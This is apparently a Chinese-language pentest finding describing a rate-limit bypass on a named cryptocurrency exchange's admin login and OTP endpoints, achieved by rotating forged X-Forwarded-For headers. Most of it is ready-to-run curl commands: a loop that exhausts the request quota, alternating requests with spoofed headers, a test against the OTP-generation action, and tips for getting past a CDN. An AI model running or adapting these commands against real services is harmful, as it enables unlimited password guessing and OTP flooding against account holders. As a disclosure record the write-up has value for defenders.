# 限速键取自客户端可控的 X-Forwarded-For → 每换一个伪造值即一份全新配额

## 适用面
任何「登录/OTP 接口 + 应用层统一拒绝文案（本例 SWW-0009）+ 前置 CDN」的后台面。
核心不是猜口令，而是**证明限速的计数键**：若该键取自客户端可控头，则限速形同虚设，
可对登录/OTP 无限施压。判定方法 = 严格 A/B/C/D 交替，只改一个头，其余请求体逐字节相同。

## 前置
- 零凭据
- `curl --noproxy '*'` 直连（走本机代理会改变出口与头部，直接产生假阴性）
- 先连续发包把当前出口 IP 的配额打满，使不带 XFF 的请求退化到统一拒绝文案
- 串行，间隔 3–4s，总次数受意图预算约束（本例 ≤50 发 / ≤5 分钟）

## 复现（A/B/C/D 四发定论）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
B='https://admin.bitbns.com/bitbns/crm/validateLogin.php?action=login'
BODY='email=<TEST_EMAIL>%40example.com&password=<REDACTED>&rand=8801'

# 0) 打满配额：不带 XFF 连发，直到出现 {"success":0,"reason":"Something Went Wrong - SWW-0009"}
for i in $(seq 1 20); do
  curl -sS -k --noproxy '*' -A "$UA" -X POST "$B" --data "$BODY"; echo; sleep 3.5
done

# A) 无 XFF → 期望统一拒绝
curl -sS -k --noproxy '*' -A "$UA" -X POST "$B" --data "$BODY"
# {"success":0,"reason":"Something Went Wrong - SWW-0009"}

# B) 加一个伪造 XFF → 期望立刻恢复真实业务判据
curl -sS -k --noproxy '*' -A "$UA" -X POST "$B" \
  -H 'X-Forwarded-For: 198.51.100.201' --data "$BODY"
# {"success":0,"reason":"OTP not set."}

# C) 去掉 XFF → 退回统一拒绝（排除随机性）
curl -sS -k --noproxy '*' -A "$UA" -X POST "$B" --data "$BODY"

# D) 换一个全新 XFF → 再次恢复（证明「每个伪造值 = 一份新配额」可无限循环）
curl -sS -k --noproxy '*' -A "$UA" -X POST "$B" \
  -H 'X-Forwarded-For: 198.51.100.202' --data "$BODY"

# E) 换 action 复验「全 action 级」而非单端点
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  'https://admin.bitbns.com/bitbns/crm/validateLogin.php?action=genOTP' \
  -H 'X-Forwarded-For: 198.51.100.78' --data 'email=<TEST_EMAIL>%40example.com&password=<REDACTED>&rand=702'
# 无 XFF 恒 SWW-0009 → 加 XFF 后立即变 {"success":0,"reason":"Invalid Email ID."}
```

## 判据
| 发射 | XFF | 期望响应 | 说明 |
|---|---|---|---|
| A | 无 | `Something Went Wrong - SWW-0009` | 配额耗尽，统一拒绝（非真实业务判据） |
| B | 198.51.100.201 | `OTP not set.` | 计数键被更换 → 恢复真实判据 |
| C | 无 | 再次 SWW-0009 | 可逆，排除随机性 |
| D | 198.51.100.202 | 再次 `OTP not set.` | 每个新值都是新配额 → 可无限施压 |

**排除项（必做，否则会误判）**
- 冷却 70s 后无 XFF 仍 SWW-0009 → 限速窗口 > 70s，不是短窗口抖动
- 更换 UA 无效 → 计数维度不含 UA
- 只有换 XFF 能立刻恢复 → 计数键 = X-Forwarded-For

## 影响
对登录/OTP 接口可无上限做在线口令验证与 OTP 施压（本例未做字典爆破，严格遵守弱凭据验证预算）。
配合「无账号锁定」即构成完整的不设防登录面。

## 失败时的常见原因
- 走代理 → 代理自己注入/覆盖 XFF，A/D 两组无差别
- 前面的 CDN 会覆写 XFF（如直接以 CF-Connecting-IP 为准）→ 伪造无效，需改从源站直连
- 站点用 REMOTE_ADDR 作键 → 换头无差异，本条不成立
- 没先打满配额 → A 组直接返回真实判据，误认为「无 XFF 也正常」，结论反了
- 请求体不一致（email/rand 变了）→ 变量没控制住，不能归因到 XFF